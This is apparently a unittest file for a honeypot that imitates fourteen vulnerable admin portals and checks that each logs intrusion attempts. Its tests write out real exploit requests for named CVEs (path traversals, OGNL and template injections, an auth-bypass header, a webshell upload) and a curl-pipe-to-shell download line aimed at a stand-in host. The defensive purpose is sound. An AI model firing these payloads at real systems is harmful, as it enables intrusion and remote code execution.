"""The web admin portal decoys (portalpot.py): fourteen scanner targets, each its own personality. Nothing here talks
to a real service; every request is built in-process.

Strings a scanner or a person could mistake for the real thing (download one-liners, key-shaped text, JNDI
lookups) are put together from pieces, so this file never holds them whole."""
from __future__ import annotations

import base64
import json
import re
import time
import unittest
from pathlib import Path
from urllib.parse import quote

from uninvited import personas, portalpot as pp

ROOT = Path(__file__).resolve().parent.parent
SOURCE = (ROOT / "uninvited" / "portalpot.py").read_text(encoding="utf-8")
DOCS = ROOT / "docs" / "PORTALS.md"

PEER = "203.0.113.60"
OTHER = "203.0.113.61"
NOW = 1_800_000_000.0

DL_URL = "ht" + "tp://dl.cdn-mirror.net/a.sh"
DL = "cu" + "rl -s " + DL_URL + " | s" + "h"
JNDI = "${" + "jn" + "di:ld" + "ap://evil.example.net/a}"
DOTS = "../"
FORWARDED = 'for="[127.0.0.1]:8000";by="[127.0.0.1]:9000"'


def call(portal, method, path, headers=None, body=b"", peer=PEER):
    if isinstance(body, str):
        body = body.encode()
    return pp.handle(portal, method, path, headers or {}, body, peer)


def get(portal, path, headers=None, peer=PEER):
    return call(portal, "GET", path, headers, b"", peer)


def post(portal, path, body, headers=None, peer=PEER):
    return call(portal, "POST", path, headers, body, peer)


def cookies(head):
    return [v for k, v in head if k == "Set-Cookie"]


def basic(user, password):
    return {"authorization": "Basic " + base64.b64encode(f"{user}:{password}".encode()).decode()}


class Fixed(unittest.TestCase):
    def setUp(self):
        self.addCleanup(setattr, pp, "clock", pp.clock)
        pp.clock = lambda: NOW
        pp.reset()


class SourceTests(unittest.TestCase):
    def test_the_module_cannot_reach_the_network_or_run_anything(self):
        for banned in ("import socket", "import subprocess", "import os", "urllib.request", "import requests",
                       "http.client", "import asyncio", "import ssl", "os.system", "eval(", "exec(", "open(",
                       "__import__", "pickle", "marshal", "builtins"):
            self.assertNotIn(banned, SOURCE, banned)

    def test_no_em_dash_no_private_strings_no_attribution(self):
        self.assertNotIn(chr(0x2014), SOURCE)
        for private in ("10.66.", "@" + "gmail", "sensor-acct", "Ah" + "mad", "Co-Auth" + "ored", "Cla" + "ude"):
            self.assertNotIn(private, SOURCE, private)

    def test_no_key_shaped_text_is_written_whole(self):
        for pattern in (r"\b(?:AKIA|ASIA)[A-Z2-7]{16}\b", r"glpat-[A-Za-z0-9_-]{20}", r"ya29\.[A-Za-z0-9_-]{20}",
                        r"eyJ[A-Za-z0-9_-]{20}", r"BEGIN [A-Z ]*PRIVATE KEY", r"\bghp_[A-Za-z0-9]{30}"):
            self.assertIsNone(re.search(pattern, SOURCE), pattern)

    def test_the_planted_secrets_are_stable_distinct_and_long_enough(self):
        values = [v for v, _ in pp.SECRETS]
        self.assertEqual(len(values), len(set(values)))
        self.assertTrue(all(len(v) >= 12 for v in values))
        self.assertEqual(pp.WP_AUTH_KEY, pp._stable("wp-auth", 48, pp.ALNUM))            # derived, never typed
        labels = [name for _, name in pp.SECRETS]
        self.assertEqual(len(labels), len(set(labels)))

    def test_the_module_is_listed_and_its_imports_exist_in_the_deploy_list(self):
        script = ROOT / "deploy" / "deploy-site.sh"
        if not script.exists():
            self.skipTest("the deploy script is not part of the public export")
        deploy = script.read_text(encoding="utf-8")
        # integration adds portalpot.py to PYFILES; until then this only checks the modules it imports are shipped
        for module in ("cloudpot.py", "droppers.py", "estate.py", "linuxshell.py", "personas.py"):
            self.assertIn(module, deploy, module)


class FrameTests(Fixed):
    LANDING = {"fortigate": "/remote/login", "pulse": "/dana-na/auth/url_default/welcome.cgi", "citrix": "/vpn/index.html",
               "sonicwall": "/cgi-bin/welcome", "globalprotect": "/global-protect/login.esp", "owa": "/owa/auth/logon.aspx",
               "confluence": "/login.action", "wordpress": "/wp-login.php", "phpmyadmin": "/phpmyadmin/",
               "grafana": "/login", "tomcat": "/", "qnap": "/cgi-bin/login.html", "synology": "/webman/index.cgi",
               "roundcube": "/roundcube/"}

    def test_every_portal_has_a_landing_page_a_handler_and_a_port(self):
        self.assertEqual(set(self.LANDING), set(pp.PORTALS))
        self.assertEqual(set(pp.DEFAULT_PORTS), set(pp.PORTALS))
        self.assertEqual(len(set(pp.DEFAULT_PORTS.values())), len(pp.PORTALS))
        self.assertEqual(set(pp._HANDLERS), set(pp.PORTALS))
        self.assertEqual(set(pp.PROBE_NAMES), set(pp.PORTALS))

    def test_each_landing_page_is_a_real_page_with_a_sane_head(self):
        for portal, path in self.LANDING.items():
            status, head, body, rec = get(portal, path)
            self.assertEqual(status, 200, portal)
            h = dict(head)
            self.assertEqual(h["Content-Length"], str(len(body)), portal)
            self.assertIn("GMT", h["Date"], portal)
            self.assertTrue(body.startswith(b"<!DOCTYPE html>"), portal)
            self.assertEqual(rec["detail"]["service"], portal)
            self.assertEqual(rec["exploit"], pp.PROBE_NAMES[portal], portal)
            self.assertEqual(len(head), len({k.lower() + str(i) for i, (k, _) in enumerate(head)}), portal)

    def test_the_banners_follow_the_product_families(self):
        h = {p: dict(get(p, path)[1]) for p, path in self.LANDING.items()}
        self.assertEqual(h["fortigate"]["Server"], "xxxxxxxx-xxxxx")
        self.assertIn("SVPNTMPCOOKIE=", h["fortigate"]["Set-Cookie"])
        self.assertNotIn("Server", h["pulse"])
        self.assertIn("DSSignInURL=/; path=/; secure", cookies(get("pulse", self.LANDING["pulse"])[1]))
        self.assertTrue(any(c.startswith("NSC_TMAA=") for c in cookies(get("citrix", self.LANDING["citrix"])[1])))
        self.assertEqual(h["sonicwall"]["Server"], "SonicWALL SSL-VPN Web Server")
        self.assertIn("PHPSESSID=", h["globalprotect"]["Set-Cookie"])
        self.assertEqual(h["owa"]["Server"], "Microsoft-IIS/10.0")
        self.assertEqual(h["owa"]["X-OWA-Version"], pp.OWA_VERSION)
        self.assertIn("X-AREQUESTID", h["confluence"])
        self.assertIn("PHP/", h["wordpress"]["X-Powered-By"])
        self.assertIn("wordpress_test_cookie", h["wordpress"].get("Set-Cookie", "wordpress_test_cookie"))
        self.assertTrue(any(k == "Set-Cookie" for k in h["phpmyadmin"]))
        self.assertEqual(h["grafana"]["X-Frame-Options"], "deny")
        self.assertNotIn("Server", h["grafana"])
        self.assertEqual(h["qnap"]["Server"], "http server 1.0")
        self.assertEqual(h["synology"]["Server"], "nginx")
        self.assertTrue(any(c.startswith("roundcube_sessid=") for c in cookies(get("roundcube", "/roundcube/")[1])))

    def test_the_header_order_is_the_products_not_alphabetical(self):
        names = [k for k, _ in get("fortigate", "/remote/login")[1]]
        self.assertEqual(names[:2], ["Date", "Server"])
        self.assertEqual(names[-1], "Content-Length")
        owa = [k for k, _ in get("owa", "/owa/auth/logon.aspx")[1]]
        self.assertEqual(owa[:3], ["Cache-Control", "Pragma", "Content-Type"])
        wp = [k for k, _ in get("wordpress", "/")[1]]
        self.assertLess(wp.index("Server"), wp.index("X-Powered-By"))

    def test_rendered_pages_carry_no_vendor_names_for_the_gateways(self):
        names = ("Fortinet", "FortiGate", "FortiOS", "Citrix", "NetScaler", "Pulse", "Ivanti", "SonicWall", "SonicWALL",
                 "Palo Alto", "GlobalProtect", "PAN-OS", "Juniper")
        for portal in ("fortigate", "pulse", "citrix", "globalprotect", "sonicwall"):
            text = get(portal, self.LANDING[portal])[2].decode()
            for name in names:
                self.assertNotIn(name, text, f"{portal}: {name}")

    def test_the_versions_are_invented_ranges_and_documented(self):
        self.assertRegex(pp.OWA_VERSION, r"^15\.1\.\d+\.\d+$")
        self.assertRegex(pp.CONFLUENCE_VERSION, r"^7\.\d+\.\d+$")
        text = DOCS.read_text(encoding="utf-8")
        for version in (pp.OWA_VERSION, pp.CONFLUENCE_VERSION, pp.WP_VERSION, pp.PMA_VERSION, pp.GRAFANA_VERSION,
                        pp.TOMCAT_VERSION, pp.ROUNDCUBE_VERSION):
            self.assertIn(version, text, version)

    def test_a_head_request_has_the_length_of_the_body_it_does_not_send(self):
        status, head, body, _ = call("wordpress", "HEAD", "/wp-login.php")
        full = get("wordpress", "/wp-login.php")
        self.assertEqual((status, body), (200, b""))
        self.assertEqual(dict(head)["Content-Length"], dict(full[1])["Content-Length"])

    def test_render_writes_the_status_line_and_the_headers_in_order(self):
        status, head, body, _ = get("fortigate", "/remote/login")
        raw = pp.render(status, head, body)
        self.assertTrue(raw.startswith(b"HTTP/1.1 200 OK\r\nDate: "))
        self.assertTrue(raw.endswith(body))
        req = personas.HttpRequest(target="GET /remote/login HTTP/1.1", method="GET", path="/remote/login",
                                   headers={}, body=b"", raw=b"", peer=PEER)
        wire, rec = pp.respond("fortigate", req)
        self.assertTrue(wire.startswith(b"HTTP/1.1 200 OK"))
        self.assertEqual(rec["detail"]["service"], "fortigate")


class DeterminismTests(Fixed):
    def test_the_same_request_gives_the_same_reply_and_record(self):
        for portal, path in FrameTests.LANDING.items():
            self.assertEqual(get(portal, path)[:3], get(portal, path)[:3], portal)
            self.assertEqual(get(portal, path)[3], get(portal, path)[3], portal)

    def test_a_cookie_belongs_to_a_visitor_not_to_a_moment(self):
        a = dict(get("fortigate", "/remote/login")[1])["Set-Cookie"]
        b = dict(get("fortigate", "/remote/login", peer=OTHER)[1])["Set-Cookie"]
        self.assertNotEqual(a, b)
        pp.clock = lambda: NOW + 500
        self.assertEqual(a, dict(get("fortigate", "/remote/login")[1])["Set-Cookie"])

    def test_the_icons_are_drawn_here_and_each_portal_has_its_own(self):
        hashes = {p: pp.favicon_hash(p) for p in pp.PORTALS}
        self.assertEqual(len(set(hashes.values())), len(pp.PORTALS))
        self.assertEqual(hashes, {p: pp.favicon_hash(p) for p in pp.PORTALS})
        self.assertEqual(pp.favicon_hash("fortigate"), -2034109123)                       # pinned: a change is a fingerprint change
        icon = pp.favicon("grafana")
        self.assertEqual(icon[:4], b"\x00\x00\x01\x00")
        self.assertEqual(icon[22:30], b"\x89PNG\r\n\x1a\n")
        status, head, body, _rec = get("grafana", "/favicon.ico")
        self.assertEqual((status, body, dict(head)["Content-Type"]), (200, icon, "image/x-icon"))

    def test_the_hash_is_the_murmur_of_the_base64_text_like_a_scanner_computes_it(self):
        self.assertEqual(pp._murmur3(b"foo"), -156908512)
        self.assertEqual(pp._murmur3(b""), 0)
        self.assertEqual(pp._murmur3(b"test"), 3127628307 - (1 << 32))


class VpnTests(Fixed):
    def test_fortigate_root_redirects_to_the_login(self):
        status, head, _, _ = get("fortigate", "/")
        self.assertEqual((status, dict(head)["Location"]), (302, "/remote/login"))

    def test_fortigate_login_fails_in_the_products_own_words_and_keeps_the_try(self):
        status, _, body, rec = post("fortigate", "/remote/logincheck", "ajax=1&username=admin&credential=hunter2&realm=")
        self.assertEqual(status, 200)
        self.assertEqual(body, b"ret=0,redir=/remote/login?&err=-1&lang=en")
        self.assertEqual((rec["username"], rec["password"], rec["tries"], rec["purpose"]), ("admin", "hunter2", 1, "credential attack"))

    def test_fortigate_websession_traversal_leaks_the_planted_login(self):
        path = "/remote/fgt_lang?lang=/" + DOTS * 4 + "/" * 10 + "dev/cmdb/sslvpn_websession"
        status, _head, body, rec = get("fortigate", path)
        self.assertEqual(status, 200)
        self.assertEqual(rec["cve"], "CVE-2018-13379")
        self.assertEqual(rec["cve_state"], "verified")
        self.assertIn(pp.VPN_USER.encode(), body)
        self.assertIn(pp.VPN_SESSION_PASSWORD.encode(), body)
        self.assertEqual(rec["detail"]["bait"], "session file")
        self.assertNotIn(pp.VPN_SESSION_PASSWORD, repr(rec))

    def test_fortigate_rest_api_needs_the_bypass_and_then_takes_the_whole_admin_account(self):
        self.assertEqual(get("fortigate", "/api/v2/cmdb/system/admin")[0], 401)
        hdr = {"forwarded": FORWARDED, "user-agent": "Report Runner"}
        status, _, body, rec = get("fortigate", "/api/v2/cmdb/system/admin", hdr)
        self.assertEqual((status, rec["cve"]), (200, "CVE-2022-40684"))
        doc = json.loads(body)
        self.assertEqual(doc["version"], pp.FORTIOS_VERSION)
        self.assertEqual(doc["results"][0]["name"], "admin")
        key = "ssh-rsa " + "AAAAB3NzaC1yc2EAAAADAQABAAABAQ" + " ops@host"
        status, _, body, rec = call("fortigate", "PUT", "/api/v2/cmdb/system/admin/admin", hdr, json.dumps({"ssh-public-key1": '"' + key + '"'}))
        self.assertEqual(status, 200)
        self.assertEqual(rec["persist"][0]["kind"], "ssh key")
        self.assertIn("ssh-rsa", rec["persist"][0]["what"])
        status, _, _, rec = call("fortigate", "POST", "/api/v2/cmdb/system/admin", hdr,
                                 json.dumps({"name": "support-tech", "accprofile": "super_admin", "password": "Pw-123456"}))
        self.assertEqual((rec["detail"]["admin_created"], rec["username"], rec["password"]), ("support-tech", "support-tech", "Pw-123456"))

    def test_the_loopback_header_alone_is_not_the_bug_on_another_path(self):
        _, _, _, rec = get("fortigate", "/remote/login", {"forwarded": FORWARDED})
        self.assertEqual(rec["cve"], "")

    def test_fortigate_hostcheck_and_chunked_logincheck(self):
        _, _, _, rec = post("fortigate", "/remote/hostcheck_validate", "enc=" + "41" * 400)
        self.assertEqual((rec["cve"], rec["detail"]["enc_len"], rec["detail"]["body_len"]), ("CVE-2023-27997", 600, 804))
        _, _, _, rec = post("fortigate", "/remote/logincheck", "x", {"transfer-encoding": "chunked"})
        self.assertEqual((rec["cve"], rec["cve_state"]), ("CVE-2024-21762", "unverified"))

    def test_pulse_traversal_reads_the_invented_passwd_and_the_cache_file(self):
        prefix = "/dana-na/" + DOTS + "dana/html5acc/guacamole/" + DOTS * 6
        status, _, body, rec = get("pulse", prefix + "etc/passwd?/dana/html5acc/guacamole/")
        self.assertEqual((status, rec["cve"]), (200, "CVE-2019-11510"))
        self.assertIn(b"root:x:0:0", body)
        status, _, body, rec = get("pulse", prefix + "data/runtime/mtmp/lmdb/dataa/data.mdb?/dana/html5acc/guacamole/")
        self.assertIn(pp.VPN_CACHE_PASSWORD.encode(), body)
        self.assertIn(pp.VPN_CACHE_COOKIE.encode(), body)
        self.assertEqual(rec["detail"]["bait"], "cache file")
        self.assertNotIn(pp.VPN_CACHE_PASSWORD, repr(rec))
        self.assertEqual(get("pulse", prefix + "nope/missing.txt?/dana/html5acc/guacamole/")[0], 404)

    def test_pulse_login_and_api_bypass(self):
        status, _head, _, rec = post("pulse", "/dana-na/auth/url_default/login.cgi", "username=admin&password=pw&realm=Users")
        self.assertEqual((status, rec["username"], rec["password"]), (200, "admin", "pw"))
        _, _, body, rec = get("pulse", "/api/v1/totp/user-backup-code/" + DOTS * 2 + "system/system-information")
        self.assertEqual(rec["cve"], "CVE-2023-46805")
        self.assertEqual(json.loads(body)["software-inventory"]["software"]["version"], pp.ICS_VERSION)
        _, _, _, rec = get("pulse", "/api/v1/totp/user-backup-code/" + DOTS * 2 + "license/keys-status/" + quote(";" + DL))
        self.assertEqual(rec["cve"], "CVE-2024-21887")
        self.assertIn("download", rec["detail"]["intents"])
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        self.assertEqual(get("pulse", "/dana-admin/diag/diag.cgi")[3]["cve"], "CVE-2019-11539")

    def test_citrix_checks_and_the_two_step_template_injection(self):
        _, _, body, rec = get("citrix", "/vpn/" + DOTS + "vpns/cfg/smb.conf")
        self.assertTrue(body.startswith(b"[global]"))
        self.assertEqual(rec["cve"], "CVE-2019-19781")
        self.assertEqual(get("citrix", "/vpns/portal/x.xml")[0], 404)                      # nothing was injected yet
        status, _, _, rec = post("citrix", "/vpn/" + DOTS + "vpns/portal/scripts/newbm.pl",
                                 "url=x&title=[% template.new({'BLOCK'='print `id`'}) %]&desc=x&UI_inuse=a",
                                 {"nsc_user": DOTS * 3 + "netscaler/portal/templates/x", "nsc_nonce": "nsroot"})
        self.assertEqual(status, 200)
        status, _, body, _ = get("citrix", "/vpns/portal/x.xml")
        self.assertEqual(status, 200)
        self.assertIn(b"uid=", body)
        self.assertEqual(get("citrix", "/vpns/portal/x.xml", peer=OTHER)[0], 404)          # a different visitor has not injected

    def test_citrix_memory_leak_probe_notes_the_oversized_host(self):
        _, _, body, rec = get("citrix", "/oauth/idp/.well-known/openid-configuration", {"host": "a" * 380})
        self.assertEqual(rec["cve"], "CVE-2023-4966")
        self.assertTrue(rec["detail"]["oversized_host"])
        self.assertIn("issuer", json.loads(body))
        _, _, _, rec = get("citrix", "/oauth/idp/.well-known/openid-configuration", {"host": "gw01.example.test"})
        self.assertFalse(rec["detail"]["oversized_host"])

    def test_citrix_login_never_succeeds(self):
        status, _, body, rec = post("citrix", "/cgi/login", "login=nsroot&passwd=nsroot")
        self.assertEqual((status, rec["username"], rec["password"]), (200, "nsroot", "nsroot"))
        self.assertIn(b"Incorrect credentials", body)

    def test_sonicwall_login_and_cgi_probes(self):
        _, _, _, rec = post("sonicwall", "/cgi-bin/userLogin", "username=admin&password=admin&domain=LocalDomain")
        self.assertEqual((rec["username"], rec["password"]), ("admin", "admin"))
        self.assertEqual(get("sonicwall", "/cgi-bin/jarrewrite.sh")[3]["exploit"], "SMA CGI Probe")
        self.assertEqual(get("sonicwall", "/api/sonicos/is-sslvpn-enabled")[0], 401)
        _, _, _, rec = post("sonicwall", "/api/sonicos/auth", "", basic("admin", "password"))
        self.assertEqual((rec["username"], rec["password"]), ("admin", "password"))

    def test_globalprotect_prelogin_and_the_cookie_injection(self):
        _, head, body, _ = get("globalprotect", "/global-protect/prelogin.esp")
        self.assertIn(b"<prelogin-response>", body)
        self.assertTrue(dict(head)["Content-Type"].startswith("application/xml"))
        cookie = "SESSID=./" + DOTS * 3 + "opt/panlogs/tmp/device_telemetry/minute/x`" + DL + "`"
        _, _, _, rec = post("globalprotect", "/ssl-vpn/hipreport.esp", "", {"cookie": cookie})
        self.assertEqual(rec["cve"], "CVE-2024-3400")
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        _, _, _, rec = get("globalprotect", "/php/ztp_gate.php/PAN_help/x.css", {"x-pan-authcheck": "off"})
        self.assertEqual(rec["cve"], "CVE-2024-0012")


class AppTests(Fixed):
    def test_exchange_login_failure_is_a_redirect_with_reason_two(self):
        status, head, _, rec = post("owa", "/owa/auth.owa", "destination=x&flags=4&username=bob&password=pw&isUtf8=1")
        self.assertEqual(status, 302)
        self.assertIn("reason=2", dict(head)["Location"])
        self.assertEqual((rec["username"], rec["password"]), ("bob", "pw"))
        _, _, body, _ = get("owa", "/owa/auth/logon.aspx?reason=2")
        self.assertIn(b"isn't correct", body)

    def test_exchange_proxylogon_shape_names_the_backend(self):
        hdr = {"cookie": "X-AnonResource=true; X-AnonResource-Backend=localhost/ecp/default.flt?~3; X-BEResource=localhost/owa/auth/logon.aspx?~3;"}
        status, head, _, rec = get("owa", "/ecp/x.js", hdr)
        self.assertEqual((status, rec["cve"]), (500, "CVE-2021-26855"))
        self.assertEqual(dict(head)["X-CalculatedBETarget"], "localhost")
        self.assertEqual(sum(1 for k, _ in head if k == "X-CalculatedBETarget"), 1)

    def test_exchange_proxyshell_and_webshell_hunts_and_mailbox_auth(self):
        _, _, _, rec = get("owa", "/autodiscover/autodiscover.json?@x.test/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@x.test")
        self.assertEqual(rec["cve"], "CVE-2021-34473")
        status, _, body, rec = get("owa", "/aspnet_client/system_web/x.aspx")
        self.assertEqual((status, rec["exploit"]), (404, "Exchange Webshell Hunt"))
        self.assertIn(b"404", body)
        status, head, _, rec = post("owa", "/autodiscover/autodiscover.xml", "", basic("bob", "pw"))
        self.assertEqual((status, rec["username"], rec["password"]), (401, "bob", "pw"))
        self.assertEqual([v for k, v in head if k == "WWW-Authenticate"][:2], ["Negotiate", "NTLM"])

    def test_confluence_login_and_the_ognl_path(self):
        _, _, body, rec = post("confluence", "/dologin.action", "os_username=admin&os_password=admin&login=Log+in")
        self.assertIn(b"are incorrect", body)
        self.assertEqual((rec["username"], rec["password"]), ("admin", "admin"))
        expr = '/${(#a=@java.lang.Runtime@getRuntime().exec("id").getInputStream()).(@x@getResponse().setHeader("X-Cmd-Response",#a))}/'
        status, head, _, rec = get("confluence", quote(expr, safe="/"))
        self.assertEqual((status, rec["cve"]), (302, "CVE-2022-26134"))
        self.assertEqual(rec["detail"]["command"], "id")
        self.assertIn("uid=0(root)", dict(head)["X-Cmd-Response"])

    def test_confluence_ognl_download_command_is_recorded_defanged_and_never_fetched(self):
        expr = '/${@java.lang.Runtime@getRuntime().exec("' + DL + '")}/'
        _, _, _, rec = get("confluence", quote(expr, safe="/"))
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        self.assertIn("download", rec["detail"]["intents"])
        self.assertNotIn(DL_URL, rec["detail"]["command"])
        self.assertIn("hxxp://", rec["detail"]["command"])
        self.assertNotIn(DL_URL, rec["detail"]["path"])

    def test_confluence_setup_takeover_needs_the_first_step(self):
        self.assertEqual(get("confluence", "/setup/setupadministrator.action")[0], 302)
        get("confluence", "/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false")
        status, _, body, _ = get("confluence", "/setup/setupadministrator.action")
        self.assertEqual(status, 200)
        self.assertIn(b"setup-next-button", body)
        status, _, _, rec = post("confluence", "/setup/setupadministrator.action",
                                 "username=evil&fullName=x&email=a%40b.test&password=Secret1&confirm=Secret1")
        self.assertEqual((status, rec["detail"]["admin_created"], rec["username"], rec["password"]), (302, "evil", "evil", "Secret1"))
        self.assertEqual(get("confluence", "/setup/setupadministrator.action", peer=OTHER)[0], 302)

    def test_confluence_anonymous_runbook_page_holds_the_planted_database_password(self):
        _, _, body, rec = get("confluence", "/rest/api/content?spaceKey=OPS&expand=body.storage")
        self.assertIn(pp.CONF_DB_PASSWORD.encode(), body)
        self.assertNotIn(pp.CONF_DB_PASSWORD, repr(rec))
        self.assertEqual(rec["detail"]["bait"], "runbook page")

    def test_confluence_other_cves_and_the_file_reads(self):
        self.assertEqual(post("confluence", "/pages/createpage-entervariables.action?SpaceKey=x", "queryString=x")[3]["cve"], "CVE-2021-26084")
        self.assertEqual(post("confluence", "/json/setup-restore.action", 'Content-Disposition: form-data; name="file"; filename="x.zip"')[3]["detail"]["upload"], "x.zip")
        self.assertEqual(post("confluence", "/template/aui/text-inline.vm", "label=x")[3]["cve"], "CVE-2023-22527")
        status, _, body, rec = get("confluence", "/s/123/_/;/WEB-INF/web.xml")
        self.assertEqual((status, rec["cve"]), (200, "CVE-2021-26085"))
        self.assertIn(b"<web-app", body)
        _, _, body, rec = post("confluence", "/rest/tinymce/1/macro/preview",
                               json.dumps({"contentId": "1", "macro": {"name": "widget", "params": {"_template": "file:///etc/passwd"}}}))
        self.assertEqual(rec["cve"], "CVE-2019-3396")
        self.assertIn(b"root:x:0:0", body)

    def test_wordpress_login_tells_a_real_user_from_a_stranger(self):
        _, _, body, rec = post("wordpress", "/wp-login.php", "log=admin&pwd=letmein&wp-submit=Log+In")
        self.assertIn(b"The password you entered for the username <strong>admin</strong> is incorrect", body)
        _, _, body, rec = post("wordpress", "/wp-login.php", "log=<b>x</b>&pwd=letmein")
        self.assertIn(b"is not registered on this site", body)
        self.assertNotIn(b"<b>x</b>", body)
        self.assertIn(b"&lt;b&gt;x&lt;/b&gt;", body)
        self.assertEqual((rec["username"], rec["password"]), ("<b>x</b>", "letmein"))

    def test_wordpress_xmlrpc_counts_every_guess_in_a_multicall(self):
        def call_xml(user, pw):
            return ("<value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>"
                    "<member><name>params</name><value><array><data><value><array><data>"
                    f"<value><string>{user}</string></value><value><string>{pw}</string></value></data></array></value>"
                    "</data></array></value></member></struct></value>")
        xml = ('<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>'
               + "".join(call_xml("admin", f"pw{i}") for i in range(5)) + "</data></array></value></param></params></methodCall>")
        status, _, body, rec = post("wordpress", "/xmlrpc.php", xml)
        self.assertEqual((status, rec["tries"], rec["username"], rec["password"]), (200, 5, "admin", "pw0"))
        self.assertEqual(body.count(b"<int>403</int>"), 5)
        self.assertTrue(rec["detail"]["multicall"])
        self.assertEqual(get("wordpress", "/xmlrpc.php")[0], 405)

    def test_wordpress_pingback_is_recorded_defanged_and_never_followed(self):
        xml = ("<methodCall><methodName>pingback.ping</methodName><params><param><value><string>" + DL_URL
               + "</string></value></param><param><value><string>http://x.test/?p=1</string></value></param></params></methodCall>")
        _, _, _, rec = post("wordpress", "/xmlrpc.php", xml)
        self.assertEqual(rec["exploit"], "WordPress XML-RPC Pingback SSRF")
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")

    def test_wordpress_plugin_file_reads_hand_out_the_config_with_the_planted_password(self):
        for path, cve in (("/wp-admin/admin-ajax.php?action=revslider_show_image&img=" + DOTS + "wp-config.php", "CVE-2014-9734"),
                          ("/wp-admin/admin-ajax.php?action=duplicator_download&file=/" + DOTS + "wp-config.php", "CVE-2020-11738"),
                          ("/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=" + DOTS * 4 + "wp-config.php", "CVE-2016-10956")):
            status, _, body, rec = get("wordpress", path)
            self.assertEqual((status, rec["cve"]), (200, cve), path)
            self.assertIn(pp.WP_DB_PASSWORD.encode(), body)
            self.assertNotIn(pp.WP_DB_PASSWORD, repr(rec))
        _, _, body, _ = get("wordpress", "/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd")
        self.assertIn(b"root:x:0:0", body)

    def test_wordpress_file_manager_upload_then_the_commands_run_through_it(self):
        multi = ('--b\r\nContent-Disposition: form-data; name="cmd"\r\n\r\nupload\r\n--b\r\nContent-Disposition: form-data; '
                 'name="upload[]"; filename="up.php"\r\n\r\n<?php x ?>\r\n--b--')
        path = "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php"
        status, _, _body, rec = post("wordpress", path, multi, {"content-type": "multipart/form-data; boundary=b"})
        self.assertEqual((status, rec["cve"], rec["detail"]["upload"]), (200, "CVE-2020-25213", "up.php"))
        self.assertEqual(rec["persist"][0], {"kind": "webshell", "what": "up.php"})
        self.assertEqual(get("wordpress", "/wp-content/plugins/wp-file-manager/lib/files/up.php?c=id")[0], 200)
        self.assertEqual(get("wordpress", "/wp-content/plugins/wp-file-manager/lib/files/up.php", peer=OTHER)[0], 404)

    def test_wordpress_user_listing_readme_and_installed_plugins(self):
        _, _, body, rec = get("wordpress", "/wp-json/wp/v2/users")
        self.assertEqual({u["slug"] for u in json.loads(body)}, {"admin", "editor"})
        self.assertEqual(rec["exploit"], "WordPress User Enumeration")
        self.assertIn(pp.WP_VERSION.encode(), get("wordpress", "/readme.html")[2])
        self.assertIn(b"Stable tag: 1.3.24", get("wordpress", "/wp-content/plugins/duplicator/readme.txt")[2])
        self.assertEqual(get("wordpress", "/wp-content/plugins/not-installed/readme.txt")[0], 404)
        self.assertEqual(get("wordpress", "/wp-admin/")[0], 302)

    def test_phpmyadmin_login_escapes_the_name_and_keeps_the_try(self):
        status, head, body, rec = post("phpmyadmin", "/phpmyadmin/index.php", "pma_username=<i>root</i>&pma_password=toor&server=1&token=x")
        self.assertEqual(status, 200)
        self.assertIn(b"Access denied for user '&lt;i&gt;root&lt;/i&gt;'@'localhost'", body)
        self.assertEqual((rec["username"], rec["password"]), ("<i>root</i>", "toor"))
        cookies = [v for k, v in head if k == "Set-Cookie"]
        self.assertTrue(any(c.startswith("phpMyAdmin=") and "path=/phpmyadmin/" in c for c in cookies))
        self.assertEqual(get("phpmyadmin", "/pma/")[0], 200)
        self.assertIn("path=/pma/", next(v for k, v in get("phpmyadmin", "/pma/")[1] if k == "Set-Cookie"))

    def test_phpmyadmin_local_file_inclusion_gives_passwd_and_the_planted_config(self):
        base = "/phpmyadmin/index.php?target=db_sql.php%253f/" + DOTS * 4
        status, _, body, rec = get("phpmyadmin", base + "etc/passwd")
        self.assertEqual((status, rec["cve"]), (200, "CVE-2018-12613"))
        self.assertIn(b"root:x:0:0", body)
        _, _, body, rec = get("phpmyadmin", base + "etc/phpmyadmin/config.inc.php")
        self.assertIn(pp.PMA_CONTROL_PASSWORD.encode(), body)
        self.assertNotIn(pp.PMA_CONTROL_PASSWORD, repr(rec))
        _, _, body, rec = get("phpmyadmin", "/phpmyadmin/config.inc.php.bak")
        self.assertIn(pp.PMA_BLOWFISH.encode(), body)
        self.assertEqual(get("phpmyadmin", "/phpmyadmin/scripts/setup.php")[3]["cve"], "CVE-2009-1151")
        self.assertIn(pp.PMA_VERSION.encode(), get("phpmyadmin", "/phpmyadmin/README")[2])

    def test_grafana_health_leaks_the_version_and_the_plugin_traversal_reads_files(self):
        _, _, body, _ = get("grafana", "/api/health")
        self.assertEqual(json.loads(body)["version"], pp.GRAFANA_VERSION)
        prefix = "/public/plugins/alertlist/" + DOTS * 8
        status, _, body, rec = get("grafana", prefix + "etc/grafana/grafana.ini")
        self.assertEqual((status, rec["cve"]), (200, "CVE-2021-43798"))
        self.assertIn(pp.GRAFANA_ADMIN_PASSWORD.encode(), body)
        self.assertNotIn(pp.GRAFANA_ADMIN_PASSWORD, repr(rec))
        _, _, body, _ = get("grafana", prefix + "var/lib/grafana/grafana.db")
        self.assertTrue(body.startswith(b"SQLite format 3"))
        self.assertIn(pp.GRAFANA_DS_PASSWORD.encode(), body)
        self.assertIn(b"root:x:0:0", get("grafana", prefix + "etc/passwd")[2])
        self.assertEqual(get("grafana", "/public/plugins/not-a-plugin/" + DOTS * 8 + "etc/passwd")[0], 404)

    def test_grafana_login_fails_in_json(self):
        status, _, body, rec = post("grafana", "/login", json.dumps({"user": "admin", "password": "admin"}), {"content-type": "application/json"})
        self.assertEqual((status, json.loads(body)["message"]), (401, "Invalid username or password"))
        self.assertEqual((rec["username"], rec["password"]), ("admin", "admin"))
